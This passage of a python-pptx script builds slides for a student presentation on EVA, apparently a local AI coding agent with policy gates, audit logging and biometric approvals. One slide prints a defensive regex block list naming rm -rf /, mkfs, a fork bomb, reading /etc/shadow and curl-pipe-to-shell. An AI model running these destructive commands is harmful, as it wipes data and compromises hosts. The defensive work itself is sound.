        ["Audit Trail", "Proprietary cloud logs", "Ephemeral session logs", "None", ("SHA-256 Hash-Chained JSONL Log", C_TEAL_DARK, True)],
        ["Operating Cost", "$10–$20 / user / mo", "$3–$15 / MTok API usage", "Embedding + DB hosting", ("$0.00 Local / Amortized Cloud", C_TEAL_DARK, True)],
    ]
    add_table(s5, 0.48, 0.92, 12.37, 3.68,
              headers=["Dimension", "Cloud Copilots", "Unbounded CLI Agents", "Vector RAG Engines", "EVA Operating Layer"],
              rows=comp_rows, col_widths=[1.8, 2.3, 2.5, 2.3, 3.47],
              header_bg=C_NAVY, font_size=9.5, header_size=10.0,
              highlight_col=4, highlight_bg=C_TEAL_BG)

    _, cy = add_card(s5, 0.48, 4.72, 12.37, 2.24,
                     "Five Explicit Research Gaps Bridged by EVA (Section 2.3 -> Phases 18–22)",
                     fill_color=C_LIGHT_SLATE, border_color=C_NAVY,
                     header_fill=C_NAVY, title_size=12.0)
    add_bullets(s5, 0.62, cy, 12.08, 1.72, [
        ("Gap 1 -> Phase 18 (Syntactic Slicing): ", "Compiler-grade TypeScript AST outlines without C++ Tree-Sitter build overhead.", C_TEAL_DARK),
        ("Gap 2 -> Phase 19 (Anti-Bloat Governance): ", "Deterministic 7-step YAGNI ladder & stdlib-first discipline prior to generation.", C_TEAL_DARK),
        ("Gap 3 -> Phase 20 (Atomic Rollback): ", "In-memory diff validation + CodeReviewAuditor + Vitest byte-exact snapshot restore.", C_TEAL_DARK),
        ("Gap 4 -> Policy Core (Zero-Trust Split): ", "Isolates probabilistic LLM planning from deterministic 4-tier PolicyEngine & SHA-256 logs.", C_NAVY),
        ("Gap 5 -> Phase 21 (Out-of-Band Biometrics): ", "Zero-dependency RFC 6455 WebSocket + HMAC-SHA256 mobile FaceID/TouchID approvals.", C_TEAL_DARK),
    ], font_size=10.2, space_after=2)

    add_notes(s5, (
        "Table 2.1 contrasts EVA directly against Cloud Copilots, Unbounded CLI Agents, and Vector RAG engines across "
        "seven architectural dimensions. Only EVA unites AST slicing, 100 percent offline Ollama execution, a 4-tier "
        "biometric security policy, Vitest-backed self-healing rollback, and SHA-256 hash-chained auditing—bridging five "
        "explicit research gaps across Phases 18 through 22."
    ))

    # =========================================================================
    # SLIDE 6 — SYSTEM ARCHITECTURE: SIX-LAYER TOPOLOGY & EXECUTION PIPELINE
    # =========================================================================
    s6 = prs.slides.add_slide(blank)
    add_chrome(s6, 6, "System Architecture: Six-Layer Topology & Execution Pipeline",
               "Aman Verma", "PO3 · PO5")

    add_textbox(s6, 0.48, 0.88, 6.08, 0.28,
                "Figure 3.1 · High-Level Six-Layer Topology",
                font_size=11.5, bold=True, color=C_NAVY, align=PP_ALIGN.CENTER)
    add_picture_fit(s6, asset("fig_3_1.png"), 0.48, 1.18, 6.08, 5.26, border_color=C_BORDER)

    add_textbox(s6, 6.76, 0.88, 6.08, 0.28,
                "Figure 3.2 · End-to-End Orchestration & Policy Pipeline",
                font_size=11.5, bold=True, color=C_NAVY, align=PP_ALIGN.CENTER)
    add_picture_fit(s6, asset("fig_3_2.png"), 6.76, 1.18, 6.08, 5.26, border_color=C_BORDER)

    add_rect(s6, 0.48, 6.52, 12.37, 0.44, fill_color=C_DARK_NAVY, rounded=True)
    add_textbox(s6, 0.62, 6.56, 12.10, 0.36,
                "Zero-Bypass Pipeline:  SpeechNormalizer (0.008 ms)  ->  IntentResolver (0.018 ms)  ->  ASTSymbolParser  ->  AgentBrain  ->  PolicyEngine  ->  ToolRouter (36 Tools)",
                font_size=10.5, bold=True, color=C_CODE_ACCENT, font_name=FONT_CODE,
                align=PP_ALIGN.CENTER, anchor=MSO_ANCHOR.MIDDLE)

    add_notes(s6, (
        "EVA decouples user interaction, reasoning, governance, and execution across six layers shown in Figure 3.1. "
        "Figure 3.2 traces the end-to-end zero-bypass pipeline: voice or CLI requests are normalized in 8 microseconds, "
        "disambiguated in 18 microseconds, AST-sliced, filtered through YAGNI and PolicyEngine gates, and dispatched by "
        "ToolRouter to 36 verified tools."
    ))

    # =========================================================================
    # SLIDE 7 — AWARE CONTEXT OPTIMIZATION ENGINE [POST-MID-VIVA · PHASE 18]
    # =========================================================================
    s7 = prs.slides.add_slide(blank)
    add_chrome(s7, 7, "Aware Context Optimization Engine",
               "Aman Verma", "PO1 · PO3 · PO5", post_mid_badge="POST-MID-VIVA · PHASE 18")

    # Left 55%: Figure 3.3
    add_textbox(s7, 0.48, 0.88, 6.75, 0.26,
                "Figure 3.3 · AST Context Engine & Semantic Token Compaction",
                font_size=11.0, bold=True, color=C_NAVY, align=PP_ALIGN.CENTER)
    add_picture_fit(s7, asset("fig_3_3.png"), 0.48, 1.16, 6.75, 5.15, border_color=C_TEAL)

    add_code_box(s7, 0.48, 6.38, 6.75, 0.60, "",
                 ["$ eva tokens analyze core/planner/AgentBrain.ts executeGoal",
                  "$ eva tokens status   # [============----] 74.2% · Saved: 148,620 tok"],
                 font_size=8.8)

    # Right 44%: 4 Analytical Cards
    _, y1 = add_card(s7, 7.38, 0.90, 5.47, 1.56,
                     "1. ASTSymbolParser.ts (core/context/)",
                     fill_color=C_TEAL_BG, border_color=C_TEAL, title_color=C_TEAL_DARK, title_size=12.0)
    add_bullets(s7, 7.50, y1 - 0.02, 5.24, 1.12, [
        ("Engine: ", "Native TypeScript Compiler API (ts.createSourceFile())—zero C++ Tree-Sitter build overhead."),
        ("Slicing: ", "Preserves target method body & stubs inactive methods (// ... [truncated])."),
    ], font_size=10.2, space_after=3)

    _, y2 = add_card(s7, 7.38, 2.54, 5.47, 1.32,
                     "2. ContextPruner.ts (Boilerplate & Diffs)",
                     fill_color=C_LIGHT_SLATE, border_color=C_BORDER, title_color=C_NAVY, title_size=12.0)
    add_bullets(s7, 7.50, y2 - 0.02, 5.24, 0.90, [
        ("Compaction: ", "Strips license headers, verbose JSDoc blocks & repeated blank lines."),
        ("Diff Slices: ", "sliceGitDiff() & indexDirectory() build compact repo maps."),
    ], font_size=10.2, space_after=3)

    _, y3 = add_card(s7, 7.38, 3.94, 5.47, 1.56,
                     "3. TokenBudgetRadar.ts & Tools (+2 Tools)",
                     fill_color=C_LIGHT_SLATE, border_color=C_BORDER, title_color=C_NAVY, title_size=12.0)
    add_bullets(s7, 7.50, y3 - 0.02, 5.24, 1.12, [
        ("Quota Ledger: ", "Persists ~/.eva/context/budget.json; renders ASCII gauges & WARN/EXCEEDED alerts."),
        ("Limit Radar: ", "Detects Claude weekly rate limits; exposes context.analyze & context.budget."),
    ], font_size=10.2, space_after=3)

    add_rect(s7, 7.38, 5.58, 5.47, 1.40, fill_color=C_NAVY, rounded=True)
    add_textbox(s7, 7.52, 5.66, 5.20, 0.28, "VERIFIED AST TOKEN REDUCTION IMPACT",
                font_size=10.5, bold=True, color=C_CODE_ACCENT)
    add_bullets(s7, 7.52, 5.96, 5.20, 0.96, [
        ("76.3% – 96.3% Cut: ", "AgentBrain.ts compressed 18,007 -> 662 tokens (-96.3%).", C_CODE_ACCENT),
        ("85.0% Mean AST Cut: ", "Saves $39.24 – $520.35 per 100K Claude Sonnet queries.", C_CODE_ACCENT),
    ], font_size=10.2, color=C_WHITE, space_after=3)

    add_notes(s7, (
        "Moving to our post-midterm work, Phase 18 introduces the Aware Context Engine. Instead of compiling C++ "
        "Tree-Sitter binaries, ASTSymbolParser uses the native TypeScript Compiler API to emit structural outlines and "
        "stub inactive methods. Combined with ContextPruner and TokenBudgetRadar, it slashes AgentBrain.ts from 18,007 "
        "to 662 tokens—a 96.3 percent reduction."
    ))

    # =========================================================================
    # SLIDE 8 — AUTONOMOUS SELF-HEALING REFACTOR LOOP [POST-MID-VIVA · PHASE 20]
    # =========================================================================
    s8 = prs.slides.add_slide(blank)
    add_chrome(s8, 8, "Autonomous Self-Healing Refactor Loop",
               "Aman Verma", "PO3 · PO4 · PO5", post_mid_badge="POST-MID-VIVA · PHASE 20")

    # Left 58%: Figure 3.5
    add_textbox(s8, 0.48, 0.88, 7.35, 0.26,
                "Figure 3.5 · Closed-Loop Autonomous Self-Healing Refactor Sequence",
                font_size=11.0, bold=True, color=C_NAVY, align=PP_ALIGN.CENTER)
    add_picture_fit(s8, asset("fig_3_5.png"), 0.48, 1.16, 7.35, 5.18, border_color=C_TEAL)

    add_code_box(s8, 0.48, 6.40, 7.35, 0.58, "",
                 ["$ eva refactor src/core/planner/AgentBrain.ts --goal \"Simplify regex\" [--dry-run]",
                  "Tool: dev.self_healing_refactor (SENSITIVE) | 11 Vitest tests in self_healing_refactor.test.ts"],
                 font_size=8.7)

    # Right 40%: 5-Step Transactional Guarantee
    _, cy = add_card(s8, 7.98, 0.90, 4.87, 4.72,
                     "5-Step Transactional Rollback Guarantee",
                     fill_color=C_LIGHT_SLATE, border_color=C_TEAL,
                     header_fill=C_TEAL, title_size=12.5)
    add_bullets(s8, 8.10, cy, 4.63, 4.22, [
        ("1. Pristine Snapshot: ", "Captures in-memory & disk backups in ~/.local/share/eva/backups/refactor_<ts>/.", C_NAVY),
        ("2. In-Memory Diff Validation: ", "DiffEngine.applyMultiFileAtomic() verifies all unified diff hunks before disk I/O.", C_NAVY),
        ("3. Pre-Flight Static Audit: ", "Atomic disk write gated by CodeReviewAuditor (requires Score >= 75, 0 secrets).", C_NAVY),
        ("4. Automated Regression Suite: ", "Executes npx vitest run across affected unit & integration suites.", C_NAVY),
        ("5. Byte-Exact Rollback: ", "Any audit violation or non-zero test exit restores S_final = S_0 cleanly.", C_CRIMSON),
    ], font_size=10.6, space_after=8)

    add_rect(s8, 7.98, 5.72, 4.87, 1.26, fill_color=C_AMBER_BG, line_color=C_AMBER, line_pt=1.3, rounded=True)
    add_textbox(s8, 8.12, 5.80, 4.60, 0.28,
                "Objective O4 Invariant (Zero-Regression):",
                font_size=11.0, bold=True, color=C_AMBER_DARK)
    add_textbox(s8, 8.12, 6.10, 4.60, 0.80,
                "Dry-run preview supported (zero disk writes). Tested against secret leaks, hunk mismatches, and deliberate Vitest failures—100% rollback verified.",
                font_size=10.2, color=C_SLATE)

    add_notes(s8, (
        "Phase 20 eliminates silent regressions through a 5-step transactional refactor loop. SelfHealingLoop captures "
        "pristine disk snapshots, DiffEngine validates multi-file patches in memory, CodeReviewAuditor enforces a "
        "score of at least 75 with zero secrets, and Vitest verifies correctness—guaranteeing byte-exact rollback on "
        "failure. I now hand over to Aman Raj for security and our mobile gateway."
    ))

    # =========================================================================
    # SLIDE 9 — NBA ENGINEERING DESIGN CONSTRAINTS & RISK MATRIX
    # =========================================================================
    s9 = prs.slides.add_slide(blank)
    add_chrome(s9, 9, "NBA Engineering Design Constraints & Risk Matrix",
               "Aman Raj", "PO2 · PO3 · PO6 · PO7 · PO8")

    add_textbox(s9, 0.48, 0.88, 6.20, 0.28,
                "Table 3.1 · NBA 7-Dimension Engineering Design Constraints",
                font_size=11.2, bold=True, color=C_NAVY)
    add_table(s9, 0.48, 1.18, 6.20, 5.76,
              headers=["Constraint", "Challenge", "EVA Architectural Solution"],
              rows=[
                  ["Economic", "High API token fees", "AST compression (-85% avg) + $0.00 local Ollama"],
                  ["Environmental", "Cloud energy & water", "Apple Silicon (<30W) + pruned cloud payloads"],
                  ["Social", "RSI / motor impairment", "Hands-free native PTT voice & Tara TTS loop"],
                  ["Political / Legal", "GDPR/CCPA residency", "Local-first execution + regex secret redaction"],
                  ["Ethical", "Autonomous accountability", "Biometric human signoff on SENSITIVE/CRITICAL"],
                  ["Health & Safety", "Ergonomic strain", "Voice-driven IDE/terminal workflows"],
                  ["Sustainability", "npm dependency rot", "Zero-dep Node.js stdlib & TS Compiler API"],
              ],
              col_widths=[1.35, 1.75, 3.10], header_bg=C_NAVY, font_size=9.5, header_size=10.0)

    add_textbox(s9, 6.84, 0.88, 6.01, 0.28,
                "Table 1.2 · Technical Risk Mitigation Matrix (R1–R6)",
                font_size=11.2, bold=True, color=C_NAVY)
    add_table(s9, 6.84, 1.18, 6.01, 5.76,
              headers=["ID & Risk", "Severity", "Architectural Mitigation"],
              rows=[
                  ["R1 · Token Bloat &\nQuota Exhaustion", ("CRITICAL", C_CRIMSON, True),
                   "ASTSymbolParser strips inactive bodies (-80% to -96%)."],
                  ["R2 · Hallucinated\nCode Regressions", ("CRITICAL", C_CRIMSON, True),
                   "SelfHealingLoop snapshots, runs Vitest, rolls back."],
                  ["R3 · Prompt-Injected\nShell Payloads", ("EXTREME", C_CRIMSON, True),
                   "PolicyEngine regex blocks rm -rf, mkfs, fork bombs."],
                  ["R4 · Workspace\nPath Traversal", ("SEVERE", C_AMBER_DARK, True),
                   "Canonical fs.realpathSync against workspace whitelist."],
                  ["R5 · Local WebSocket\nReplay / MITM", ("SEVERE", C_AMBER_DARK, True),
                   "6-digit PIN, HMAC-SHA256, 30s TTL & nonce cache."],
                  ["R6 · Unattended\nApproval Deadlocks", ("HIGH", C_AMBER, True),
                   "RFC 6455 Mobile Companion FaceID/TouchID push."],
              ],
              col_widths=[1.85, 0.98, 3.18], header_bg=C_CRIMSON, font_size=9.3, header_size=10.0)

    add_notes(s9, (
        "Thank you Aman. I am Aman Raj, Security and Companion Gateway Lead. Slide 9 maps EVA against all seven NBA "
        "engineering constraints—ranging from zero-cost local inference to GDPR residency and stdlib longevity—alongside "
        "our six-item technical risk register R1 through R6, pairing every Extreme or Critical risk with a concrete "
        "architectural defense."
    ))

    # =========================================================================
    # SLIDE 10 — ZERO-TRUST SECURITY ARCHITECTURE & CAPABILITY GATES
    # =========================================================================
    s10 = prs.slides.add_slide(blank)
    add_chrome(s10, 10, "Zero-Trust Security Architecture & Capability Gates",
               "Aman Raj", "PO3 · PO8 · PSO1")

    # 3 Pillars
    _, p1y = add_card(s10, 0.48, 0.92, 3.96, 3.72,
                      "1. 4-Tier Deterministic PolicyEngine",
                      fill_color=C_LIGHT_SLATE, border_color=C_NAVY,
                      header_fill=C_NAVY, title_size=12.0)
    add_bullets(s10, 0.60, p1y, 3.72, 3.20, [
        ("READ (Tier 0): ", "Safe inspection (fs.read, git.status). Autonomous + audit.", C_TEAL_DARK),
        ("NORMAL (Tier 1): ", "Low-impact actions (app.launch, browser.open). Autonomous.", C_NAVY),
        ("SENSITIVE (Tier 2): ", "File writes, git.commit, terminal.exec. Policy/human gate.", C_AMBER_DARK),
        ("CRITICAL (Tier 3): ", "Deletes, keys, arbitrary shell. Mandatory biometric signoff / DENY.", C_CRIMSON),
        ("Fail-Closed Rule: ", "Unknown tools or Zod errors trigger immediate DENY.", C_NAVY),
    ], font_size=10.0, space_after=5)

    _, p2y = add_card(s10, 4.68, 0.92, 4.18, 3.72,
                      "2. 12 Capability Gates (CapabilityPermissions)",
                      fill_color=C_LIGHT_SLATE, border_color=C_TEAL,
                      header_fill=C_TEAL, title_size=12.0)
    add_bullets(s10, 4.80, p2y, 3.94, 3.20, [
        ("OS & UI (3): ", "APPLICATION_CONTROL, INPUT_CONTROL, SCREEN_CAPTURE.", C_NAVY),
        ("Files & Shell (3): ", "FILESYSTEM_READ, FILESYSTEM_WRITE, TERMINAL_EXECUTION.", C_NAVY),
        ("Network & AI (3): ", "AI_PROVIDER_ACCESS, BROWSER_CONTROL, NETWORK_ACCESS.", C_NAVY),
        ("Creds & Comms (3): ", "CREDENTIAL_ACCESS, EXTERNAL_COMMUNICATION, SYSTEM_INFO.", C_NAVY),
        ("CLI Control: ", "eva permissions [list|grant|deny|revoke] with optional TTL expiry.", C_TEAL_DARK),
    ], font_size=10.0, space_after=5)

    _, p3y = add_card(s10, 9.10, 0.92, 3.75, 3.72,
                      "3. Tamper-Evident AuditLogger",
                      fill_color=C_LIGHT_SLATE, border_color=C_CRIMSON,
                      header_fill=C_CRIMSON, title_size=12.0)
    add_bullets(s10, 9.22, p3y, 3.51, 3.20, [
        ("Append-Only Log: ", "~/.eva/audit/audit.log (JSONL) records every call.", C_NAVY),
        ("Hash Chaining: ", "SHA-256 link (prevHash -> hash) rooted at GENESIS_BLOCK.", C_CRIMSON),
        ("Tamper Proof: ", "Altering any historical line breaks downstream hashes.", C_NAVY),
        ("Secret Redaction: ", "redactSecrets() scrubs API/SSH keys prior to disk write.", C_NAVY),
    ], font_size=10.0, space_after=5)

    # Bottom Code Strip: Appendix A ToolContract
    add_code_box(s10, 0.48, 4.78, 12.37, 2.18,
                 "Appendix A · Universal Runtime Contract & Zod Enforcement (core/tools/ToolContract.ts)",
                 [
                     "export type RiskLevel = 'READ' | 'NORMAL' | 'SENSITIVE' | 'CRITICAL';",
                     "export interface ToolContract<TIn = unknown, TOut = unknown> {",
                     "  readonly name: string;  readonly riskLevel: RiskLevel;  readonly timeoutMs: number;",
                     "  readonly inputSchema: z.ZodType<TIn>;  readonly outputSchema: z.ZodType<TOut>;",
                     "  execute(params: TIn, ctx: ExecutionContext): Promise<ToolResult<TOut>>;",
                     "  verify(params: TIn, res: ToolResult<TOut>, ctx: ExecutionContext): Promise<VerificationResult>;",
                     "}",
                 ], font_size=9.8)

    add_notes(s10, (
        "EVA's zero-trust core rests on three deterministic pillars. First, PolicyEngine classifies all 36 tools across "
        "READ, NORMAL, SENSITIVE, and CRITICAL tiers, failing closed on ambiguity. Second, CapabilityPermissions "
        "enforces 12 domain gates with TTL expiry. Third, AuditLogger writes an append-only JSONL ledger chained via "
        "SHA-256 hashes from GENESIS_BLOCK, backed by strict Zod ToolContract schemas."
    ))

    # =========================================================================
    # SLIDE 11 — STRIDE THREAT MODEL & DESTRUCTIVE COMMAND GUARDRAILS
    # =========================================================================
    s11 = prs.slides.add_slide(blank)
    add_chrome(s11, 11, "STRIDE Threat Model & Destructive Command Guardrails",
               "Aman Raj", "PO3 · PO4 · PSO1")

    stride_rows = [
        [("Spoofing", C_NAVY, True), "WebSocket Gateway", "Rogue LAN client impersonates phone",
         "6-digit PIN pairing + HMAC-SHA256 frame signatures."],
        [("Tampering", C_NAVY, True), "Tool Arguments", "Parameter injection in tool calls",
         "Strict Zod schema parsing stripping unwhitelisted fields."],
        [("Repudiation", C_NAVY, True), "Audit Trail", "Denying or altering execution logs",
         "Append-only SHA-256 hash chain from GENESIS_BLOCK."],
        [("Info Disclosure", C_NAVY, True), "Logs & Prompts", "API/SSH keys leak to disk/cloud",
         "Deterministic regex secret scrubbers (redactSecrets)."],
        [("Denial of Service", C_NAVY, True), "Agent Loop", "Runaway recursion or fork bombs",
         "50-call cap, 10m task / 30s tool timeout, cycle detector."],
        [("Priv. Escalation", C_CRIMSON, True), "Host OS Shell", "Prompt-injected destructive shell cmd",
         "PolicyEngine regex DENY + mobile biometric signoff."],
    ]
    add_table(s11, 0.48, 0.92, 7.62, 6.00,
              headers=["STRIDE Threat", "Target Asset", "Attack Vector", "Implemented Defense (Table 4.3)"],
              rows=stride_rows, col_widths=[1.32, 1.32, 1.98, 3.00],
              header_bg=C_NAVY, font_size=9.5, header_size=10.0)

    # Right 38%: Regex Guardrail Box + Injection/Traversal defenses
    add_code_box(s11, 8.26, 0.92, 4.59, 3.10,
                 "PolicyEngine.ts · FORBIDDEN_PATTERNS (Appendix A)",
                 [
                     "const FORBIDDEN_PATTERNS = [",
                     "  /\\brm\\s+-[a-zA-Z]*[rf].*\\//i,  // rm -rf /",
                     "  /\\bmkfs\\b/i,                    // disk format",
                     "  /:\\(\\)\\s*\\{\\s*:\\|:&\\s*\\};:/,       // fork bomb",
                     "  /\\bcat\\s+\\/etc\\/(?:passwd|shadow)/i,",
                     "  /curl\\b.*\\|\\s*(?:ba)?sh/i       // pipe shell",
                     "];",
                     "// Any match -> Immediate DENY (0.0% FNR)",
                 ], font_size=8.8)

    _, dy = add_card(s11, 8.26, 4.16, 4.59, 2.76,
                     "Injection & Path Traversal Hardening",
                     fill_color=C_CRIMSON_BG, border_color=C_CRIMSON,
                     header_fill=C_CRIMSON, title_size=11.8)
    add_bullets(s11, 8.38, dy, 4.35, 2.26, [
        ("Indirect Prompt Injection: ", "Browser/web reads wrapped in <UNTRUSTED_EXTERNAL_CONTENT>; LLM cannot self-escalate.", C_CRIMSON),
        ("Path Traversal Defense: ", "Canonical path.resolve + fs.realpathSync checks against allowedWorkspacePath.", C_NAVY),
        ("Safe Process Spawning: ", "execFile() argument arrays avoid sh -c interpolation.", C_NAVY),
    ], font_size=10.0, space_after=5)

    add_notes(s11, (
        "Slide 11 details our full STRIDE threat model from docs/threat-model.md. Every vector—from LAN spoofing and "
        "parameter tampering to DoS loops and shell escalation—has a deterministic countermeasure. On the right, "
        "PolicyEngine's FORBIDDEN_PATTERNS regex guardrail blocks destructive patterns like rm -rf /, mkfs, POSIX fork "
        "bombs, and curl-pipe-bash before any child process spawns."
    ))

    # =========================================================================
    # SLIDE 12 — PRODUCTION RFC 6455 MOBILE COMPANION GATEWAY [POST-MID-VIVA · PHASE 21]
    # =========================================================================
    s12 = prs.slides.add_slide(blank)
    add_chrome(s12, 12, "Production RFC 6455 Mobile Companion Gateway",
               "Aman Raj", "PO1 · PO3 · PO5", post_mid_badge="POST-MID-VIVA · PHASE 21")

    # Top-left: WebSocketGateway
    _, c1 = add_card(s12, 0.48, 0.92, 6.08, 2.90,
                     "WebSocketGateway.ts (core/companion/, TCP :8765/ws)",
                     fill_color=C_TEAL_BG, border_color=C_TEAL,
                     header_fill=C_TEAL, title_size=12.0)
    add_bullets(s12, 0.62, c1, 5.82, 2.36, [
        ("Zero-Dependency RFC 6455: ", "Built strictly with node:http, node:net, node:crypto—zero npm WS libs.", C_TEAL_DARK),
        ("Upgrade Handshake: ", "HTTP 101 Switching Protocols + SHA-1 Sec-WebSocket-Accept GUID.", C_NAVY),
        ("Frame Codec: ", "OpCodes 0x1 Text, 0x2 Binary (PTT audio), 0x8 Close, 0x9/0xA Ping-Pong.", C_NAVY),
        ("Unmasking & Lengths: ", "4-byte XOR client payload unmasking + 7/16/64-bit length decoding.", C_NAVY),
    ], font_size=10.5, space_after=4)

    # Top-right: DevicePairingManager
    _, c2 = add_card(s12, 6.77, 0.92, 6.08, 2.90,
                     "DevicePairingManager & Cryptographic Anti-Replay",
                     fill_color=C_LIGHT_SLATE, border_color=C_NAVY,
                     header_fill=C_NAVY, title_size=12.0)
    add_bullets(s12, 6.91, c2, 5.82, 2.36, [
        ("6-Digit PIN & QR Flow: ", "eva companion pair generates ephemeral code + eva://pair?code=... URI.", C_NAVY),
        ("HMAC-SHA256 Auth: ", "Every frame signed over deviceId:timestamp:nonce using constant-time verify.", C_NAVY),
        ("30s Replay Defense: ", "Drops stale timestamps (>30s TTL) and previously seen single-use nonces.", C_CRIMSON),
        ("Instant Revocation: ", "eva companion revoke <id> severs active sockets & blacklists device.", C_NAVY),
    ], font_size=10.5, space_after=4)

    # Bottom-left: CLI & Tools
    add_code_box(s12, 0.48, 3.96, 6.08, 2.98,
                 "CLI Family & +2 Companion Tools (34 Tools at Phase 21)",
                 [
                     "$ eva companion status              # Inspect active sockets & devices",
                     "$ eva companion pair \"Aman's iPhone\"# One-Time PIN: 275549 (300s TTL)",
                     "$ eva companion serve --port 8765   # Coexists w/ REST /ask /voice",
                     "$ eva companion revoke iphone_956   # Disconnect & revoke device",
                     "",
                     "Registered Tools:",
                     " • companion.gateway_status  [READ]      -> Port, sessions, devices",
                     " • companion.remote_approve  [SENSITIVE] -> Resolve pending approval",
                 ], font_size=9.2)

    # Bottom-right: Reference iOS & Remote PTT
    _, c3 = add_card(s12, 6.77, 3.96, 6.08, 2.98,
                     "iOS SwiftUI Integration & Remote PTT Audio Relay",
                     fill_color=C_BLUE_BG, border_color=C_BLUE_BORDER, title_color=C_NAVY, title_size=12.0)
    add_bullets(s12, 6.91, c3, 5.82, 2.40, [
        ("Native iOS Client: ", "Uses Apple URLSessionWebSocketTask + CryptoKit SymmetricKey HMAC.", C_NAVY),
        ("Biometric Hook: ", "LocalAuthentication prompts FaceID/TouchID before sending APPROVAL_RESPONSE.", C_TEAL_DARK),
        ("Remote PTT Streaming: ", "Streams binary PCM/WAV audio frames from mobile mic into desktop Speech pipeline.", C_NAVY),
        ("Test Coverage: ", "EvaMobileClient.ts + 7 tests in mobile_gateway.test.ts (100% pass).", C_NAVY),
    ], font_size=10.4, space_after=5)

    add_notes(s12, (
        "In Phase 21, following Ponytail YAGNI principles, we engineered a full RFC 6455 WebSocket Gateway on port "
        "8765 using only Node.js standard libraries—zero external WebSocket packages. Devices pair via a 6-digit PIN "
        "and QR code, authenticating every frame with HMAC-SHA256, 30-second timestamp TTLs, and single-use anti-replay "
        "nonces, supporting both iOS FaceID signoff and remote PTT audio."
    ))

    # =========================================================================
    # SLIDE 13 — OUT-OF-BAND BIOMETRIC APPROVAL FLOW [POST-MID-VIVA · PHASE 21]
    # =========================================================================
    s13 = prs.slides.add_slide(blank)
    add_chrome(s13, 13, "Out-of-Band Biometric Approval Flow",
               "Aman Raj", "PO3 · PO8 · PSO1", post_mid_badge="POST-MID-VIVA · PHASE 21")

    add_textbox(s13, 0.48, 0.88, 8.20, 0.26,
                "Figure 3.6 · Production Mobile Companion RFC 6455 Biometric Handshake",
                font_size=11.0, bold=True, color=C_NAVY, align=PP_ALIGN.CENTER)
    add_picture_fit(s13, asset("fig_3_6.png"), 0.48, 1.16, 8.20, 5.78, border_color=C_TEAL)

    # Right 31%: 4-Step Walkthrough
    _, cy = add_card(s13, 8.84, 0.90, 4.01, 6.04,
                     "4-Step Approval Execution Flow",
                     fill_color=C_LIGHT_SLATE, border_color=C_NAVY,
                     header_fill=C_NAVY, title_size=12.0)

    steps_13 = [
        ("Step 1 · Policy Interception", "AgentBrain plans git.commit or fs.write (SENSITIVE). PolicyEngine returns REQUIRE_APPROVAL."),
        ("Step 2 · Execution Suspension", "WebSocketGateway suspends workstation promise by requestId and pushes APPROVAL_REQUEST over /ws."),
        ("Step 3 · Mobile FaceID / TouchID", "iOS/Android companion displays exact tool & params, prompting LocalAuthentication biometric sensor."),
        ("Step 4 · Token Grant & Resume", "Signed APPROVAL_RESPONSE (biometricVerified: true) resolves the promise, executes the tool, and logs SHA-256 hash."),
    ]
    sy = cy + 0.02
    for idx, (st, sb) in enumerate(steps_13):
        add_rect(s13, 8.98, sy, 3.73, 1.24, fill_color=C_WHITE,
                 line_color=C_TEAL if idx == 2 else C_BORDER, line_pt=1.4 if idx == 2 else 1.0, rounded=True)
        add_textbox(s13, 9.10, sy + 0.06, 3.50, 0.28, st, font_size=10.8, bold=True,
                    color=C_TEAL_DARK if idx == 2 else C_NAVY)
        add_textbox(s13, 9.10, sy + 0.34, 3.50, 0.84, sb, font_size=9.7, color=C_SLATE, line_spacing=1.08)
        sy += 1.36

    add_notes(s13, (
        "Figure 3.6 traces an out-of-band biometric handshake end-to-end. After the RFC 6455 upgrade and HMAC-SHA256 "
        "authentication, when AgentBrain attempts a sensitive git.commit or fs.write, PolicyEngine suspends the "
        "workstation promise and dispatches an APPROVAL_REQUEST frame. Only after the developer authenticates with "
        "FaceID or TouchID on their phone does execution resume."
    ))

    # =========================================================================
    # SLIDE 14 — MATHEMATICAL & ANALYTICAL FORMULATIONS
    # =========================================================================
    s14 = prs.slides.add_slide(blank)
    add_chrome(s14, 14, "Mathematical & Analytical Formulations (Section 3.4)",
               "Aman Raj", "PO1 · PO2 · PO4")

    cards_14 = [
        ("1. Intent Classification Metrics (N = 15 Queries)", C_NAVY, C_BLUE_BG, [
            "Precision (P) = Σ TP_i / Σ (TP_i + FP_i)",
            "Recall    (R) = Σ TP_i / Σ (TP_i + FN_i)",
            "F1-Score      = 2 · (P · R) / (P + R)",
            "Accuracy (%)  = [ (1/N) · Σ_{k=1..N} I(y_hat_k = y_k) ] × 100%",
        ], "Evaluates non-literal, compound & colloquial utterances against ground-truth intents."),

        ("2. AST Compression & Cost Amortization (M = 100K)", C_TEAL, C_TEAL_BG, [
            "Compression Ratio (C_r) = 1 - (T_pruned / T_raw)",
            "Token Savings (%) (S_%) = C_r × 100%",
            "Cost Savings ($) = [ M·(T_raw - T_pruned) / 10^6 ] × Rate_model",
            "Rates: Sonnet $3/$15 · Haiku $0.80/$4 · Ollama $0.00 / MTok",
        ], "Quantifies token reduction & USD amortization across Claude/OpenAI pricing tiers."),

        ("3. Multi-Stage Pipeline Latency Model", C_AMBER, C_AMBER_BG, [
            "T_total = T_norm + T_intent + T_policy + T_TTFT",
            "Percentiles: P50 = L_[0.50·K] , P95 = L_[0.95·K] , P99 = L_[0.99·K]",
            "Mean (μ)    = (1/K) · Σ L_i",
            "Std Dev (σ) = √[ (1/K) · Σ (L_i - μ)^2 ]",
        ], "Captures deterministic CPU stages (0.031 ms total) plus local model TTFT (1.100 ms)."),

        ("4. Refactoring Convergence & Rollback Invariant", C_CRIMSON, C_CRIMSON_BG, [
            "A(S) = 1  iff  CodeReviewAudit(S) ≥ 75  ∧  0 CRITICAL alerts",
            "V(S) = 1  iff  npx vitest run exits 0",
            "S_final = S_patched   if  A(S_patched)=1 ∧ V(S_patched)=1",
            "        = S_0         else   (∀t, V(S_t) ≥ V(S_0))",
        ], "Guarantees monotonic repository correctness via byte-exact snapshot restoration."),
    ]

    positions_14 = [(0.48, 0.94), (6.77, 0.94), (0.48, 4.02), (6.77, 4.02)]
    for (ct, col, bg, eqs, desc), (cx, cy_top) in zip(cards_14, positions_14):
        _, body_y = add_card(s14, cx, cy_top, 6.08, 2.92, ct, fill_color=bg,
                             border_color=col, header_fill=col, title_size=12.0)
        add_code_box(s14, cx + 0.14, body_y, 5.80, 1.72, "", eqs, font_size=9.5)
        add_textbox(s14, cx + 0.14, body_y + 1.80, 5.80, 0.54, desc,
                    font_size=10.3, color=C_SLATE, italic=True)

    add_notes(s14, (
        "Our evaluation rests on four formal mathematical models from Section 3.4: Precision, Recall, and F1 over 15 "
        "ground-truth queries; AST compression ratio Cr and 100K-query cost amortization; linear 4-stage latency "
